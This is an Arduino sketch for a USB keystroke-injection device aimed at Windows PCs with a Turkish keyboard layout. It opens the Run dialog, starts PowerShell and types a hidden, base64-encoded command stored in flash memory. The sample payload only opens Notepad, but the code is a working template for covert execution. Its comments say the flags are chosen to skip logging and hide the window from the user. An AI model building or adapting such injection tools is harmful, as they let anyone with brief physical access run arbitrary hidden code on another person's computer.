#include <Arduino.h>
#include <Keyboard.h>
#include <avr/pgmspace.h>

const char b64[] PROGMEM = "UwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcwAgAG4AbwB0AGUAcABhAGQA"; // notepad açan base64 kodu

// Türkçe klavye (Q) düzeni için özel karakter ve tuş eşleştirmesi 
void typeCharTR(char c) {
  switch (c) {
    case 'i':  Keyboard.write('\''); break;
    case 'I':  Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('i'); delay(15); Keyboard.releaseAll(); break;
    case '-':  Keyboard.write('=');  break;
    case '=':  Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('0'); delay(15); Keyboard.releaseAll(); break;
    case '/':  Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('7'); delay(15); Keyboard.releaseAll(); break;
    case '+':  Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('4'); delay(15); Keyboard.releaseAll(); break;
    case '$':  Keyboard.press(KEY_RIGHT_ALT);  Keyboard.press('4'); delay(15); Keyboard.releaseAll(); break;
    case '\'': Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('2'); delay(15); Keyboard.releaseAll(); break;
    case '.':  Keyboard.write('/');  break;
    case ',':  Keyboard.write('\\'); break;
    case ';':  Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('\\'); delay(15); Keyboard.releaseAll(); break;
    case ':':  Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('/');  delay(15); Keyboard.releaseAll(); break;
    case '(':  Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('8');  delay(15); Keyboard.releaseAll(); break;
    case ')':  Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('9');  delay(15); Keyboard.releaseAll(); break;
    case '{':  Keyboard.press(KEY_RIGHT_ALT);  Keyboard.press('7');  delay(15); Keyboard.releaseAll(); break;
    case '}':  Keyboard.press(KEY_RIGHT_ALT);  Keyboard.press('0');  delay(15); Keyboard.releaseAll(); break;
    case '[':  Keyboard.press(KEY_RIGHT_ALT);  Keyboard.press('8');  delay(15); Keyboard.releaseAll(); break;
    case ']':  Keyboard.press(KEY_RIGHT_ALT);  Keyboard.press('9');  delay(15); Keyboard.releaseAll(); break;
    default:   Keyboard.write(c); break;
  }
  delay(10);
}

// Metni karakter karakter okuyup TR-Q filtrelemesine gönderir
void typeStringTR(const char* str) {
  while (*str) { typeCharTR(*str++); }
}

// Enter tuşuna basar ve sistemin tepki vermesi için 0.8 saniye bekler
void pressEnter() {
  Keyboard.write(KEY_RETURN);
  delay(800);
}

void setup() {
  // Sistemin USB-HID sürücüsünü tanıması için 4.0 saniye bekler 
  delay(4000);
  Keyboard.begin();

  // Win + R kısayolu ile çalıştır penceresini açar 
  Keyboard.press(KEY_LEFT_GUI); // Windows tuşuna basılı tutar ve 0.1 saniye bekler
  delay(100);
  Keyboard.press('r'); // Windows tuşu basılıyken 'r' tuşuna basar ve 0.2 saniye bekler 
  delay(200);
  Keyboard.releaseAll(); // Basılı tutan tüm tuşları serbest bırakır ve 0.8 saniye bekler 
  delay(800);

  // PowerShell konsolunu başlatır ve bunun için 3.5 saniye bekler 
  typeStringTR("powershell");
  pressEnter();
  delay(3500);

  // Flash bellekteki (PROGMEM) Base64 komutunu okuyup çalıştırır
  typeStringTR("powershell -noP -sta -w 1 -enc ");                                // Sırasıyla (-noP): Profil dosyasını yüklemeden başlar ve olası izleme/loglama ayarlarını atlar   
  for (unsigned int i = 0; i < sizeof(b64) - 1; i++) {                            // (-sta): Single-threaded aparment modu, bazı COM nesneleri ve UI otomasyonu için gerekli
    typeCharTR((char)pgm_read_byte_near(b64 + i));                                // (-w 1): PowerShell penceresini gizler, kullanıcı hiçbirşey görmez 
  }
  pressEnter();

  Keyboard.end();
}

// Kodun yalnızca bir kez çalışması için içi boş bırakıldı 
void loop() {}
